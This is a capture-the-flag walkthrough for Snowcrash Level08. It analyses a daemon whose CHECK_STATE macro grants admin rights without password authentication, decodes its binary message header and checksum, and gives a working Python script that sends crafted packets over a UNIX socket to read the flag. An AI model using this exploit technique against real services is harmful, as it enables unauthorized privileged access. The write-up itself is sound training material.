# Snowcrash — Level08

## Step 1: Search for regular files belonging to the `flag08` user

```bash
find / -user flag08 -type f 2>/dev/null
```

The search reveals:

```text
/sys/fs/cgroup/system.slice/blacksun.service/memory.pressure
/opt/snowcrash/level08/blacksun
```

## Step 2: Check the current user's identity and group memberships

```bash
id
```

The output shows that `level08` belongs to the `blacksun` group (GID 4007), in addition to the `level08` and `levelgroup` groups.

## Step 3: Inspect `/opt/snowcrash/level08/` permissions

```bash
ls -l /opt/snowcrash/level08/
```

| File | Permissions | Owner | Group |
| --- | --- | --- | --- |
| `blacksun` | `-rwxr-x--` | `flag08` | `blacksun` |
| `blacksun.c` | `-rw-r----` | `root` | `level08` |

## Step 4: Inspect `/opt/snowcrash/level08/blacksun.c`

```bash
less /opt/snowcrash/level08/blacksun.c
```

### Findings

The source code of the daemon running as flag08 has a clear authentication logic vulnerability in the CHECK_STATE macro.
1. How blacksun works

The daemon:
- Runs with the privileges of flag08.
- Listens on a Unix domain socket (AF_UNIX).
- Allows level08 to connect through socket permissions 0660, assuming the intended group ownership.
- Receives commands using a custom binary protocol.
- Reads and returns the flag when an administrative command is authorized.

2. Authentication state machine

The intended authentication sequence is:
STATE_INIT  -- CMD_HELLO (magic 0xDEAD)     --> 
STATE_AUTH  -- CMD_AUTH  (Correct password) --> 
STATE_ADMIN -- CMD_ADMIN                    -->
Return flag

3. The vulnerable macro

```c
#define CHECK_STATE(ctx, required)                  \
    ( ((required) == STATE_ADMIN)                   \
      ? ((ctx)->state >= STATE_AUTH)                \
      : ((ctx)->state == (required)) )
```
When checking administrative privileges, the macro checks against STATE_AUTH instead of STATE_ADMIN.

However, STATE_AUTH represents a connection that has completed the initial handshake but has not necessarily authenticated with a password.
This is an improper authorization vulnerability.

4. Binary protocol structure

The source also defines an interesting eight-byte message header.

```c
typedef union {
    uint8_t raw[8];
    struct {
        uint8_t version : 3;
        uint8_t state   : 2;
        uint8_t cmd     : 3;
        uint32_t length;
        uint16_t checksum;
    } __attribute__((packed)) fields;
} msg_header_t;
```

1. Byte  [0]:     Command (3 bits) State (2 bits) Version (3 bits)

| Protocol part | Bits | Decimal | Binary |
| --- | --- | --- | --- |
| CMD_HELLO | 3 | 0 | 000 |
| CMD_ADMIN | 3 | 2 | 010 |
| STATE_INIT | 2 | 0 | 00 |
| STATE_AUTH | 2 | 1 | 01 |
| STATE_ADMIN | 2 | 2 | 10 |
| version | 3 | 1 | 001 |

First byte for ADMIN: CMD_ADMIN + STATE_INIT + version:
 010 00 001 → 65 (in decimal) → 41 (in hexadecimal)

First byte for HELLO: CMD_HELLO + STATE_INIT + version:
000 00 001 → 1 (in decimal) → 01 (in hexadecimal)

2. Bytes [1 - 4]: length

```c
uint32_t length; /* payload length, little-endian */
```

uint32_t is a 32-bit unsigned integer, which is 4 bytes in size.
Since Little Endian byte order is used:
02 00 00 00 → 0x00000002 → 2
This means that the payload is exactly 2 bytes long.
Length — 02 00 00 00

3. Bytes [5 - 6]: checksum + Byte  [7]: empty

```c
uint16_t checksum; /* simple XOR-16 over payload */

compute_checksum(const uint8_t * restrict buf, uint32_t len)
{
    uint16_t acc = 0;
    for (uint32_t i = 0; i < len; i++)
        acc ^= (uint16_t)buf[i] ^ (uint16_t)(i & 0xFFu);
    return acc;
}
```

A checksum is a value used to verify the integrity of the transmitted data.
XOR of all bytes and the least significant 8 bits of their indices: 
checksum = payload[0] ^ payload[1] ^ 0x01;

  10101101   (0xAD)
^ 11011110   (0xDE)
----------
  01110011   (0x73)
^ 00000001   (0x01 — index)
----------
  01110010   (0x72)

uint16_t in Little Endian: 7200

5. Bytes [8 - 9]: ADDE (0xDEAD)

Payload — AD DE
This is the actual data passed to the ADMIN command.
In Little Endian: AD DE → 0xDEAD

Full header for ADMIN:
41 02000000 7200 00 ADDE

Full header for HELLO:
01 02000000 7200 00 ADDE

## Step 5: Sending Crafted Requests to the UNIX Socket in order to get flag08

```bash
python3 -c '
import socket

s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
s.connect("/run/blacksun/blacksun.sock")

s.sendall(bytes.fromhex("0102000000720000adde"))
print(s.recv(1024))

s.sendall(bytes.fromhex("4102000000720000adde"))
print(s.recv(1024))

s.close()
'
```

- bytes.fromhex() correctly converts hexadecimal strings into raw bytes.
- sendall() ensures that all bytes are sent.
- print(s.recv(1024)) receives and displays the server's response
- recv(1024) receives up to 1024 bytes, not necessarily a complete response.
- Both requests are sent through the same UNIX socket connection.
- s.close() explicitly closes the socket.

## Conclusion

By exploiting an improper authorization vulnerability, we were able to interact with the server using its binary protocol, execute a privileged command, and retrieve the flag.

## References

- [Python — Socket Programming](https://docs.python.org/3/library/socket.html)
- [Python — bytes.fromhex()](https://docs.python.org/3/library/stdtypes.html#bytes.fromhex)
- [Python — Command-line Options](https://docs.python.org/3/using/cmdline.html#cmdoption-c)
- [Linux — UNIX Domain Sockets](https://man7.org/linux/man-pages/man7/unix.7.html)
- [Endianness](https://en.wikipedia.org/wiki/Endianness)
- [Exclusive OR (XOR)](https://en.wikipedia.org/wiki/Exclusive_or)
- [CWE-285: Improper Authorization](https://cwe.mitre.org/data/definitions/285.html)
- [CWE-862: Missing Authorization](https://cwe.mitre.org/data/definitions/862.html)